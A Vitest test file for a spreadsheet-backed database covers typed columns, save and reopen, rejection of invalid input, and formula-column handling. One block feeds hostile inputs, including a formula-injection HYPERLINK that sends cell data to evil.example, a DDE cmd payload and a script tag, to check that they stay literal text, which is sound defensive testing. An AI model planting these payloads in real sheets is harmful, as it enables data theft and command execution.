// SPDX-License-Identifier: GPL-2.0-or-later
import { beforeAll, describe, expect, it } from 'vitest';

import { AGENT, BrightlineJobsWorkbook, PERSON } from '../../../Support/Spreadsheets/Database/BrightlineJobsWorkbook';
import { SheetDatabaseLocator } from '../../../Support/Spreadsheets/Database/SheetDatabaseLocator';
import { WorkbookPackageInspector } from '../../../Support/Spreadsheets/Database/WorkbookPackageInspector';
import { SHEET_DB_ROW_ID_HEADER } from '../../../../../shared/spreadsheet/database/SheetDatabaseContracts';

// @ts-ignore -- import.meta.glob is provided by Vitest
const core = new SheetDatabaseLocator(import.meta.glob('../../../../../shared/spreadsheet/database/**/!(*.spec|*.d|SheetDatabaseContracts).ts', { eager: true }));
const inspector = new WorkbookPackageInspector();
/** Excel's day number for a calendar date (1900 system). */
const serial = (iso: string) => (Date.parse(`${ iso }T00:00:00Z`) - Date.UTC(1899, 11, 30)) / 86_400_000;

describe.skipIf(!core.built)('Sheet database column types (C1)', () => {
  let workbook: BrightlineJobsWorkbook;
  let job: string;

  beforeAll(() => {
    workbook = BrightlineJobsWorkbook.typed(core);
    job = workbook.addRow('Jobs', {
      Job: 'Water heater swap', Hours: 3.5, Price: 1250.5, Status: 'Scheduled', Owner: 'Maria Lopez', Start: '2027-01-15',
      Photos: ['Projects/brightline/heater.jpg'], Paid: true, Site: 'https://brightline.example/jobs/1', Phone: '5551234567', Notes: 'Gas line ok',
    });
    workbook = workbook.reopen();
  });

  // Story: Jonathon can give each column a type and the cells behave as that type
  // Asked: 2026-12-30 · Source: Feature Brief C (C1)
  // Catches: a column type that silently stores the wrong kind of value or loses it on save
  it('offers all twelve column types and keeps every one after save and reopen', () => {
    const types = [...workbook.table('Jobs').columns, ...workbook.table('Customers').columns].map(column => column.type);

    expect(new Set(types)).toEqual(new Set(['text', 'number', 'currency', 'status', 'person', 'date', 'link', 'rollup', 'files', 'checkbox', 'url', 'contact']));
  });

  // risk: data accuracy
  it('reads each typed cell back as its own type after save and reopen', () => {
    const value = (name: string) => workbook.value('Jobs', job, name);

    expect(value('Job')).toEqual({ type: 'text', text: 'Water heater swap' });
    expect(value('Hours')).toEqual({ type: 'number', value: 3.5 });
    expect(value('Price')).toEqual({ type: 'currency', value: 1250.5 });
    expect(value('Status')).toMatchObject({ type: 'status', optionId: 'Scheduled', label: 'Scheduled' });
    expect(value('Owner')).toEqual({ type: 'person', text: 'Maria Lopez' });
    expect(value('Start')).toMatchObject({ type: 'date' });
    expect((value('Start') as { iso: string }).iso.startsWith('2027-01-15')).toBe(true);
    expect(value('Photos')).toEqual({ type: 'files', paths: ['Projects/brightline/heater.jpg'] });
    expect(value('Paid')).toEqual({ type: 'checkbox', checked: true });
    expect(value('Site')).toEqual({ type: 'url', text: 'https://brightline.example/jobs/1' });
    expect(value('Phone')).toEqual({ type: 'contact', text: '5551234567' });
    expect(value('Notes')).toEqual({ type: 'text', text: 'Gas line ok' });
  });

  // risk: data accuracy -- Excel must see a real date and the phone number as text, not 5.55E+09
  it('stores dates as real date serials and a phone number as text in the workbook', () => {
    const date = workbook.cell('Jobs', job, 'Start').value;
    const phone = workbook.cell('Jobs', job, 'Phone');

    expect(date.kind === 'date' ? date.serial : date.kind === 'number' ? date.value : null).toBe(serial('2027-01-15'));
    expect(phone.value).toEqual({ kind: 'text', text: '5551234567' });
    expect(phone.formula).toBeUndefined();
    expect(workbook.cell('Jobs', job, 'Hours').value).toMatchObject({ kind: 'number', value: 3.5 });
  });

  // risk: data accuracy -- a typo must be refused, never stored as a broken value
  it.each([
    ['Hours', 'about three'],
    ['Price', 'lots'],
    ['Status', 'Cancelled'],
    ['Start', 'someday soon'],
    ['Paid', 'maybe'],
    ['Phone', 'call me'],
    ['Site', 'javascript:alert(1)'],
  ])('refuses %s = %j without changing the row', (column, input) => {
    const before = workbook.row('Jobs', job);
    const operation = { op: 'update-row' as const, sheetId: workbook.sheetId('Jobs'), rowId: job, values: workbook.values('Jobs', { [column]: input }) };

    expect(workbook.db.check([operation], AGENT)[0].ok).toBe(false);
    expect(workbook.apply([operation], AGENT)[0].ok).toBe(false);
    expect(workbook.row('Jobs', job)).toEqual(before);
    expect(workbook.document.save()).toMatchObject({ ok: true, unchanged: true });
  });

  // risk: data accuracy -- apply() is all-or-nothing
  it('applies nothing when one operation in a batch is invalid', () => {
    const jobs = workbook.sheetId('Jobs');
    const count = workbook.db.countRows(jobs);
    const results = workbook.apply([
      { op: 'add-row', sheetId: jobs, values: workbook.values('Jobs', { Job: 'Gutter clean' }) },
      { op: 'update-row', sheetId: jobs, rowId: job, values: workbook.values('Jobs', { Hours: 'NaN hours' }) },
    ], AGENT);

    expect(results.some(result => !result.ok)).toBe(true);
    expect(workbook.db.countRows(jobs)).toBe(count);
    expect(workbook.document.save()).toMatchObject({ ok: true, unchanged: true });
  });

  // Story: Jonathon can import a formula column as a computed, read-only Number column.
  // Asked: 2027-01-01 · Source: PR #5116 (R2-05).
  // Catches: formula columns inferred as text, empty cached results disappearing, or writes overwriting formulas.
  it('infers formula columns as read-only Number and refuses formula writes', () => {
    let workbook = BrightlineJobsWorkbook.open(core, BrightlineJobsWorkbook.plainBytes(['Qty', 'Total']));
    const jobs = workbook.sheetId('Jobs');
    workbook = workbook.editOutsideSulla([
      { op:'set-cell', sheetId:jobs, address:{ row:1, col:1 }, input:'5' },
      { op:'set-cell', sheetId:jobs, address:{ row:1, col:2 }, input:'=B2*5' },
      { op:'set-cell', sheetId:jobs, address:{ row:2, col:1 }, input:'199' },
      { op:'set-cell', sheetId:jobs, address:{ row:2, col:2 }, input:'=B3*5' },
      // Seed the cached formula values in the same import batch as the formulas.
      { op:'set-cell-result', sheetId:jobs, address:{ row:1, col:2 }, value:{ kind:'number', value:25 } },
      { op:'set-cell-result', sheetId:jobs, address:{ row:2, col:2 }, value:{ kind:'number', value:995 } },
    ]);
    workbook.applyOk([{ op:'make-table', sheetId:jobs }]);
    workbook = workbook.reopen();
    const total = workbook.column('Jobs', 'Total');
    expect(total.type).toBe('number');
    expect(total.readOnly).toBe(true);
    expect(workbook.value('Jobs', workbook.rows('Jobs')[0].rowId, 'Total')).toMatchObject({ type:'number' });
    const before = workbook.row('Jobs', workbook.rows('Jobs')[0].rowId);
    const refused = workbook.apply([{ op:'update-row', sheetId:jobs, rowId:before.rowId, values:workbook.values('Jobs', { Total: 999 }) }], AGENT);
    expect(refused.some(result => !result.ok)).toBe(true);
    expect(workbook.row('Jobs', before.rowId)).toEqual(before);
  });

  // Story: Jonathon's formula column remains numeric when one formula has a cached result and another is uncached.
  // Asked: 2027-01-01 · Source: PR #5119 review-fix addendum.
  // Catches: an empty formula cache forcing a mixed formula column to text instead of letting the numeric cache decide.
  it('infers Number from a cached numeric formula even when another formula is uncached', () => {
    let workbook = BrightlineJobsWorkbook.open(core, BrightlineJobsWorkbook.plainBytes(['Total']));
    const jobs = workbook.sheetId('Jobs');
    workbook = workbook.editOutsideSulla([
      { op:'set-cell', sheetId:jobs, address:{ row:1, col:0 }, input:'First' },
      { op:'set-cell', sheetId:jobs, address:{ row:1, col:1 }, input:'=1+1' },
      { op:'set-cell-result', sheetId:jobs, address:{ row:1, col:1 }, value:{ kind:'number', value:2 } },
      { op:'set-cell', sheetId:jobs, address:{ row:2, col:0 }, input:'Second' },
      { op:'set-cell', sheetId:jobs, address:{ row:2, col:1 }, input:'=2+2' },
    ]);
    workbook.applyOk([{ op:'make-table', sheetId:jobs }]);
    expect(workbook.column('Jobs', 'Total').type).toBe('number');
    expect(workbook.column('Jobs', 'Total').readOnly).toBe(true);
  });

  // Story: Jonathon can stop typed records at the first blank row so totals below it aren't imported as records or types.
  // Asked: 2027-01-01 · Source: PR #5116 (R2-12).
  // Catches: a later totals block being rediscovered as rows or changing inferred column types.
  it('stops Use column types at the first fully blank row', () => {
    let workbook = BrightlineJobsWorkbook.open(core, BrightlineJobsWorkbook.plainBytes(['Amount']));
    const jobs = workbook.sheetId('Jobs');
    workbook = workbook.editOutsideSulla([
      { op:'set-cell', sheetId:jobs, address:{ row:1, col:0 }, input:'Job 1' },
      { op:'set-cell', sheetId:jobs, address:{ row:1, col:1 }, input:'1' },
      { op:'set-cell', sheetId:jobs, address:{ row:2, col:0 }, input:'Job 2' },
      { op:'set-cell', sheetId:jobs, address:{ row:2, col:1 }, input:'2' },
      { op:'set-cell', sheetId:jobs, address:{ row:3, col:0 }, input:'Job 3' },
      { op:'set-cell', sheetId:jobs, address:{ row:3, col:1 }, input:'3' },
      { op:'set-cell', sheetId:jobs, address:{ row:4, col:0 }, input:'Job 4' },
      { op:'set-cell', sheetId:jobs, address:{ row:4, col:1 }, input:'4' },
      { op:'set-cell', sheetId:jobs, address:{ row:5, col:0 }, input:'Job 5' },
      { op:'set-cell', sheetId:jobs, address:{ row:5, col:1 }, input:'5' },
      { op:'set-cell', sheetId:jobs, address:{ row:7, col:0 }, input:'TOTALS' },
      { op:'set-cell', sheetId:jobs, address:{ row:8, col:0 }, input:'not a record' },
    ]);
    workbook.applyOk([{ op:'make-table', sheetId:jobs }]);
    workbook = workbook.reopen();
    expect(workbook.rows('Jobs')).toHaveLength(5);
    expect(workbook.column('Jobs', 'Amount').type).toBe('number');
    expect(workbook.rows('Jobs').every(row => workbook.value('Jobs', row.rowId, 'Amount')?.type === 'number')).toBe(true);
  });

});

describe.skipIf(!core.built)('Sheet database values stay text (formula injection and hostile input)', () => {
  // Story: Jonathon's customers and agents can type anything and the sheet never runs it
  // Asked: 2026-12-31 · Source: Epic C plan review (formula injection) and Brief C break-it charter
  // Catches: '=HYPERLINK(...)' or '=cmd|...' typed into a form or by an agent becoming a live formula
  const hostile = [
    '=HYPERLINK("http://evil.example/?d="&A2,"Click for discount")',
    "=cmd|' /C calc'!A0",
    '=1+1',
    '<script>alert("pwned")</script>',
    '<b>bold</b> & <i>tags</i>',
    '🔧 Fix 🚿 leak 👍🏽 — “quoted” 日本語',
    'line one\nline two',
    '  padded  ',
    'x'.repeat(4_990) + ' 5k end',
  ];

  // risk: data accuracy / irreversible side effects (a formula that phones home when opened in Excel)
  it.each(hostile.map(text => [text.length > 60 ? `${ text.slice(0, 40) }… (${ text.length } chars)` : text, text]))('stores %j as literal text through save and reopen', (_label, text) => {
    let workbook = BrightlineJobsWorkbook.typed(core);
    const job = workbook.addRow('Jobs', { Job: text, Owner: text, Notes: text }, AGENT);

    workbook = workbook.reopen();
    for (const column of ['Job', 'Owner', 'Notes']) {
      expect(workbook.value('Jobs', job, column)).toMatchObject({ text });
      expect(workbook.cell('Jobs', job, column).formula).toBeUndefined();
      expect(workbook.cell('Jobs', job, column).value).toEqual({ kind: 'text', text });
    }
    expect(inspector.formulaCells(workbook.bytes, 'Jobs')).toEqual([]);
  });

  // risk: data accuracy -- a person editing through the grid takes the same path
  it('keeps a person-typed leading = as text on update too', () => {
    let workbook = BrightlineJobsWorkbook.typed(core);
    const job = workbook.addRow('Jobs', { Job: 'Fence repair' });

    workbook.applyOk([{ op: 'update-row', sheetId: workbook.sheetId('Jobs'), rowId: job, values: workbook.values('Jobs', { Notes: '=SUM(A1:A9)' }) }], PERSON);
    workbook = workbook.reopen();

    expect(workbook.value('Jobs', job, 'Notes')).toEqual({ type: 'text', text: '=SUM(A1:A9)' });
    expect(inspector.formulaCells(workbook.bytes, 'Jobs')).toEqual([]);
  });
});

// Story: Jonathon can delete a middle typed record without losing records below it.
// Asked: 2027-01-01 · Source: round-two review regression.
// Catches: row-index scans stopping after a deleted middle record.
it('lists, gets, and updates records below a deleted middle record', () => {
  let workbook = BrightlineJobsWorkbook.typed(core);
  const jobs = workbook.sheetId('Jobs');
  const first = workbook.addRow('Jobs', { Job:'First' }, AGENT);
  const middle = workbook.addRow('Jobs', { Job:'Middle' }, AGENT);
  const last = workbook.addRow('Jobs', { Job:'Last' }, AGENT);
  workbook.applyOk([{ op:'delete-row', sheetId:jobs, rowId:middle }], AGENT);
  workbook = workbook.reopen();
  expect(workbook.rows('Jobs').map(row => workbook.value('Jobs', row.rowId, 'Job'))).toEqual([
    { type:'text', text:'First' }, { type:'text', text:'Last' },
  ]);
  expect(workbook.value('Jobs', last, 'Job')).toEqual({ type:'text', text:'Last' });
  workbook.applyOk([{ op:'update-row', sheetId:jobs, rowId:last, values:workbook.values('Jobs', { Job:'Updated last' }) }], AGENT);
  expect(workbook.value('Jobs', last, 'Job')).toEqual({ type:'text', text:'Updated last' });
  expect(workbook.value('Jobs', first, 'Job')).toEqual({ type:'text', text:'First' });
});

// Story: Jonathon can reopen a legacy typed table whose middle row has data but no row id.
// Asked: 2027-01-01 · Source: round-two review regression.
// Catches: legacy row-index recovery truncating every record after the missing id.
it('keeps every legacy record after a middle row with no row id', () => {
  let workbook = BrightlineJobsWorkbook.typed(core);
  const jobs = workbook.sheetId('Jobs');
  workbook.addRow('Jobs', { Job:'First' }, AGENT);
  workbook.addRow('Jobs', { Job:'Middle' }, AGENT);
  workbook.addRow('Jobs', { Job:'Last' }, AGENT);
  const rowIdCol = workbook.headerCol('Jobs', SHEET_DB_ROW_ID_HEADER);
  workbook = workbook.editOutsideSulla([{ op:'set-cell', sheetId:jobs, address:{ row:2, col:rowIdCol }, input:'' }]).reopen();
  expect(workbook.rows('Jobs').map(row => workbook.value('Jobs', row.rowId, 'Job'))).toEqual([
    { type:'text', text:'First' }, { type:'text', text:'Middle' }, { type:'text', text:'Last' },
  ]);
});

// Story: Jonathon can type a record directly below the last record in the grid and see it after reopen.
// Asked: 2027-01-01 · Source: round-two review regression.
// Catches: grid-entered data without a row id being omitted from listRows after the next session opens.
it('lists a grid-typed record directly under the last record after reopen', () => {
  let workbook = BrightlineJobsWorkbook.typed(core);
  workbook.addRow('Jobs', { Job: 'Existing' }, AGENT);
  workbook = workbook.editOutsideSulla([
    { op:'set-cell', sheetId:workbook.sheetId('Jobs'), address:{ row:2, col:0 }, input:'Typed in grid' },
  ]).reopen();

  expect(workbook.rows('Jobs').map(row => workbook.value('Jobs', row.rowId, 'Job'))).toEqual([
    { type:'text', text:'Existing' }, { type:'text', text:'Typed in grid' },
  ]);
});

// Story: Jonathon can add a record before a totals footer without turning the footer into a record.
// Asked: 2027-01-01 · Source: round-two review regression (R2-12).
// Catches: addRow appending after a blank gap or later reopening rediscovering the totals block.
it('inserts a new record before a blank-gap totals footer and keeps the footer out of records', () => {
  let workbook = BrightlineJobsWorkbook.open(core, BrightlineJobsWorkbook.plainBytes(['Amount']));
  const jobs = workbook.sheetId('Jobs');
  workbook = workbook.editOutsideSulla([
    { op:'set-cell', sheetId:jobs, address:{ row:1, col:0 }, input:'First' },
    { op:'set-cell', sheetId:jobs, address:{ row:1, col:1 }, input:'1' },
    { op:'set-cell', sheetId:jobs, address:{ row:2, col:0 }, input:'Second' },
    { op:'set-cell', sheetId:jobs, address:{ row:2, col:1 }, input:'2' },
    { op:'set-cell', sheetId:jobs, address:{ row:4, col:0 }, input:'TOTALS' },
    { op:'set-cell', sheetId:jobs, address:{ row:4, col:1 }, input:'3' },
  ]);
  workbook.applyOk([{ op:'make-table', sheetId:jobs }]);
  workbook = workbook.reopen();
  workbook.addRow('Jobs', { Job:'Inserted', Amount: 3 }, AGENT);
  workbook = workbook.reopen();

  expect(workbook.rows('Jobs').map(row => workbook.value('Jobs', row.rowId, 'Job'))).toEqual([
    { type:'text', text:'First' }, { type:'text', text:'Second' }, { type:'text', text:'Inserted' },
  ]);
  expect(workbook.columnTexts('Jobs', 'Job')).toContain('TOTALS');
  expect(workbook.rows('Jobs').some(row => {
    const job = workbook.value('Jobs', row.rowId, 'Job');
    return job?.type === 'text' && job.text === 'TOTALS';
  })).toBe(false);
});
